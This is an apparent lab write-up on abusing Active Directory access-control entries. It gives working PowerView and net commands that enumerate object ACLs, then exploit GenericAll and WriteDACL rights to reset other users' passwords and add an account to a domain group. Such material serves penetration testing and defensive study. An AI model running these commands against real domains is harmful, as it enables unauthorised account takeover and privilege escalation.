# Enumeration

## PowerView

Download [here](https://github.com/PowerShellMafia/PowerSploit/blob/master/Recon/PowerView.ps1)

```powershell
PS C:\> . .\PowerView.ps1 # Import-Module .\PowerView.ps1
PS C:\> Get-ObjectAcl -Identity jieliau
PS C:\> ConvertFrom-SID S-1-5-21-1950291551-507372081-2478178116-512
xdrlab\Domain Admins
```

<figure><img src=".gitbook/assets/Screenshot 2024-08-22 at 9.50.39 AM.png" alt=""><figcaption></figcaption></figure>

The above picture shows the SID: S-1-5-21-1950xxx-xxx-xxx-512 has the **GenericAll** privilege to S-1-5-21-1950-xxx-xxx-xxx-1119 which is **xdrlab\jieliau** this user

We use _**ConvertFrom-SID**_ to get S-1-5-21-1950xxx-xxx-xxx-512 is the **xdrlab\Domain Admins** group

## 2 Attack Vectors

Abuse the following 2 privileges

### GenericAll

```powershell
PS C:\> Get-DomainUser | Get-ObjectAcl -ResolveGUIDs | Foreach-Object {$_ | Add-Member -NotePropertyName Identity -NotePropertyValue (ConvertFrom-SID $_.SecurityIdentifier.value) -Force; $_} | Foreach-Object {if ($_.Identity -eq $("$env:UserDomain\$env:Username")) {$_}}
```

<figure><img src=".gitbook/assets/Screenshot 2024-08-22 at 10.44.07 AM.png" alt=""><figcaption></figcaption></figure>

The above shows **xdrlab\jieliau** has the **GenericAll** access to TestService1 user. We can change the password to TestService1&#x20;

```bash
C:\> net user testservice1 1234@mytEstlAb /domain
```

The same concept can apply to _**ForceChangePassword**_, _**AllExtendedRights**_ access as well as the domain group

```powershell
PS C:\> Get-DomainGroup | Get-ObjectAcl -ResolveGUIDs | Foreach-Object {$_ | Add-Member -NotePropertyName Identity -NotePropertyValue (ConvertFrom-SID $_.SecurityIdentifier.value) -Force; $_} | Foreach-Object {if ($_.Identity -eq $("$env:UserDomain\$env:Username")) {$_}}
```

```powershell
PS C:\> net group testgroup jieliau /add /domain
```

### WriteDACL

If you find your account has the WriteDACL to one object, you can add GenericAll to this object

```powershell
PS C:\> Add-DomainObjectAcl -TargetIdentity testservice2 -PrincipalIdentity jieliau -Rights All
```

```powershell
PS C:\> net user testservice2 1234@mytEstlAb /domain
```

## Other Tools

* BloodHound
  * [https://github.com/SpecterOps/BloodHound](https://github.com/SpecterOps/BloodHound)
  * [https://github.com/BloodHoundAD/BloodHound/tree/master](https://github.com/BloodHoundAD/BloodHound/tree/master)
* SharpHound
  * [https://github.com/BloodHoundAD/SharpHound](https://github.com/BloodHoundAD/SharpHound)
* AzureHound
  * [https://github.com/BloodHoundAD/AzureHound](https://github.com/BloodHoundAD/AzureHound)

## Good Resources

* [https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-active-directory-acls-aces](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-active-directory-acls-aces)
* [https://book.hacktricks.xyz/windows-hardening/active-directory-methodology/acl-persistence-abuse](https://book.hacktricks.xyz/windows-hardening/active-directory-methodology/acl-persistence-abuse)
